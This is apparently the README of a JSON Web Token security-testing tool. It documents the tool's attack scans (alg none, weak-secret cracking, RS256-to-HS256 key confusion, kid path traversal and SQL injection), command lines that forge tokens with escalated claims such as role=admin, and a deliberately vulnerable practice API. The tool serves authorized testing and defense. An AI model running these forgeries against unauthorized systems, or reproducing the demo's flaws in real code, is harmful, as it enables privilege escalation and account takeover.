# JWTear

Decode, crack, forge and attack JSON Web Tokens. One Python file, standard library only.

Only test applications you own or are authorized to test.

## Attacks

`jwtear scan` sends a valid request first, then one attack token at a time, and reports which ones the endpoint accepts:

| Attack | What acceptance means | Severity |
|---|---|---|
| Invalid signature | the signature is not verified at all | critical |
| `alg: none` (`none`, `None`, `NONE`, `nOnE`) | unsigned tokens are trusted | critical |
| Weak HMAC secret | the secret is in the wordlist, so anyone can mint tokens | critical |
| RS256 to HS256 key confusion | the server's public key works as an HMAC secret | critical |
| `kid` path traversal to `/dev/null` | the key is read from a file path the attacker chooses | critical |
| `kid` SQL injection | the key comes from SQL built with the `kid` header | critical |
| Expired token | `exp` is not enforced | medium |

Attack tokens can carry changed claims, such as `--set role=admin`, so an accepted attack proves the privilege escalation too.

`jwtear decode` also flags:
- a missing `exp` or a very long lifetime
- `jku` and `x5u` headers
- sensitive-looking claims in the readable payload

## Usage

```bash
# read a token
python3 jwtear.py decode eyJhbGciOi...

# find a weak HMAC secret (bundled list of 140 common secrets, or your own)
python3 jwtear.py crack eyJhbGciOi... -w rockyou.txt

# forge: new claims with a known secret, alg none, or key confusion
python3 jwtear.py forge eyJhbGciOi... --secret changeme --set role=admin --set exp=9999999999
python3 jwtear.py forge eyJhbGciOi... --alg none --set sub=admin
python3 jwtear.py forge eyJhbGciOi... --pubkey server_public.pem --set role=admin

# attack an endpoint
python3 jwtear.py scan eyJhbGciOi... --url https://api.example.com/me --set role=admin
python3 jwtear.py scan eyJhbGciOi... --url https://api.example.com/me --jwks https://api.example.com/.well-known/jwks.json
python3 jwtear.py scan eyJhbGciOi... --url https://app.example.com/account --cookie session -o results.json
```

- **Where the token goes:** `--header` changes where it is sent (default `Authorization: Bearer {token}`), and `--cookie NAME` sends it as a cookie instead.
- **Exit code:** 1 when any attack is accepted, so a scan can gate a CI job.

Example against the bundled demo:

```text
[*] Scanning http://127.0.0.1:8800/api/confusion with a RS256 token
[*] Baseline: valid token -> HTTP 200, no token -> HTTP 401
  [rejected] invalid signature (HTTP 401)
  [rejected] alg=none (HTTP 401)
  ...
  [ACCEPTED] key confusion RS256->HS256 (variant 1) (HTTP 200)
  [rejected] kid path traversal to /dev/null (HTTP 401)
  [rejected] kid SQL injection (HTTP 401)
[*] 10 requests, 1 attack(s) accepted
  [CRITICAL] key confusion RS256->HS256 (variant 1): The server verifies HS* tokens with its RSA public key as the HMAC secret.
```

## Practice target

`demo/vulnerable_api.py` is a deliberately vulnerable API with one flaw per endpoint, and one endpoint done right:

```bash
pip install cryptography
python3 demo/vulnerable_api.py            # http://127.0.0.1:8800
curl -s http://127.0.0.1:8800/token/kid   # get a token, then scan /api/kid
```

| Endpoint | Flaw |
|---|---|
| `/api/none` | accepts `alg: none` |
| `/api/weak` | HS256 with the secret `secret123` |
| `/api/confusion` | RS256, but trusts the `alg` header (public key at `/public.pem` and `/.well-known/jwks.json`) |
| `/api/kid` | builds SQL from the `kid` header |
| `/api/noexp` | weak secret, and `exp` is never checked |
| `/api/secure` | none: HS256 only, strong secret, `exp` enforced |

It binds to 127.0.0.1 only. Never expose it.

## Tests

```bash
pip install -r requirements-dev.txt
pytest
```

The suite covers encoding, signing, cracking the jwt.io example secret, and JWK-to-PEM conversion checked against OpenSSL's output. It also runs a full scan against every demo endpoint and asserts exactly which attacks succeed. GitHub Actions runs it on Python 3.10 to 3.14.

## License

MIT, see [LICENSE](LICENSE).
